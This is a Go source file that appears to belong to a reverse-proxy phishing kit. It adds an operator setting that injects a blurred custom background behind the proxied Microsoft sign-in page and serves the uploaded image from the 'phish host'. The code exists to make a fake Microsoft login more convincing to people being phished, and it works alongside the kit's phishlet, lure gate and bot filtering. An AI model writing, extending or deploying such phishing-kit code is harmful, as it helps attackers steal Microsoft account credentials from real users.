package proxy

import (
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
)

// loginBackground is the operator's choice for the sign-in page: a blurred
// image painted behind the Microsoft card. It is a process-wide setting, pushed
// by the dashboard when settings load and whenever they are saved, so a change
// takes effect on the next page load without a restart.
type loginBackground struct {
	Enabled bool
	URL     string
}

// loginBgPath is where an uploaded background is served on the phish host.
// The dashboard writes the bytes to data/loginbg.img and points the style at
// this path, so the picture travels with the install instead of living on
// some third-party host that can rate-limit or disappear.
const loginBgPath = "/__lbg"

var loginBg atomic.Value

// SetLoginBackground stores the current background choice. Called by the
// dashboard on start and on every settings save.
func SetLoginBackground(enabled bool, url string) {
	loginBg.Store(loginBackground{Enabled: enabled, URL: strings.TrimSpace(url)})
}

func currentLoginBackground() loginBackground {
	if v, ok := loginBg.Load().(loginBackground); ok {
		return v
	}
	return loginBackground{}
}

// loginBackgroundStyle builds the style block that paints the background. It
// returns "" when the feature is off, the URL is empty, or the URL is not a
// plain http(s) or data:image reference, so a stray value cannot inject CSS.
func loginBackgroundStyle(rawURL string) string {
	u := strings.TrimSpace(rawURL)
	if u == "" {
		return ""
	}
	lower := strings.ToLower(u)
	if !strings.HasPrefix(lower, "https://") && !strings.HasPrefix(lower, "http://") && !strings.HasPrefix(lower, "data:image/") && !strings.HasPrefix(lower, "/") {
		return ""
	}
	u = strings.NewReplacer("\r", "", "\n", "", "\\", "\\\\", `"`, `\"`, "(", `\(`, ")", `\)`).Replace(u)
	return `<style id="ev-login-bg">` +
		`html{background:#fff}` +
		`body{background:transparent!important}` +
		`body::before{content:"";position:fixed;inset:-24px;background:url("` + u + `") center center/cover no-repeat;filter:blur(8px);z-index:0;pointer-events:none}` +
		`.outer{position:absolute;z-index:1}` +
		`.inner,.sign-in-box{border-radius:8px;box-shadow:0 10px 40px rgba(0,0,0,.28)!important}` +
		`</style>`
}

// isLoginHost reports whether an upstream host serves the sign-in page, which
// is where the background belongs. The phishlet's login domain is the primary
// one; login.live.com carries the personal-account variant of the same page.
func (e *Engine) isLoginHost(origHost string) bool {
	h := strings.ToLower(origHost)
	if h == "login.live.com" {
		return true
	}
	if p := e.config.Get(); p != nil {
		if ld := strings.ToLower(p.Login.Domain); ld != "" && h == ld {
			return true
		}
		for _, ph := range p.ProxyHosts {
			sub := strings.ToLower(ph.PhishSub)
			if (sub == "login" || sub == "loginlive") && h == strings.ToLower(ph.Orig()) {
				return true
			}
		}
	}
	return false
}

// injectAfterHead splices snippet just after the opening <head> tag. Returns
// body unchanged when there is no head to anchor to.
func injectAfterHead(body, snippet string) string {
	lower := strings.ToLower(body)
	i := strings.Index(lower, "<head")
	if i == -1 {
		return body
	}
	j := strings.Index(body[i:], ">")
	if j == -1 {
		return body
	}
	pos := i + j + 1
	return body[:pos] + snippet + body[pos:]
}

// loginBgFile is the uploaded image on disk, relative to the data directory.
const loginBgFile = "loginbg.img"

// serveLoginBg answers the uploaded background on the phish host. It runs
// before botguard and the lure gate so the login page can always fetch it,
// and it is a no-op when no image has been uploaded.
func (e *Engine) serveLoginBg(w http.ResponseWriter, r *http.Request) bool {
	if r.URL.Path != loginBgPath {
		return false
	}
	dir := ""
	if e.store != nil {
		dir = e.store.dir
	}
	if dir == "" {
		http.NotFound(w, r)
		return true
	}
	data, err := os.ReadFile(filepath.Join(dir, loginBgFile))
	if err != nil {
		http.NotFound(w, r)
		return true
	}
	w.Header().Set("Content-Type", http.DetectContentType(data))
	w.Header().Set("Cache-Control", "public, max-age=86400")
	w.Write(data)
	return true
}
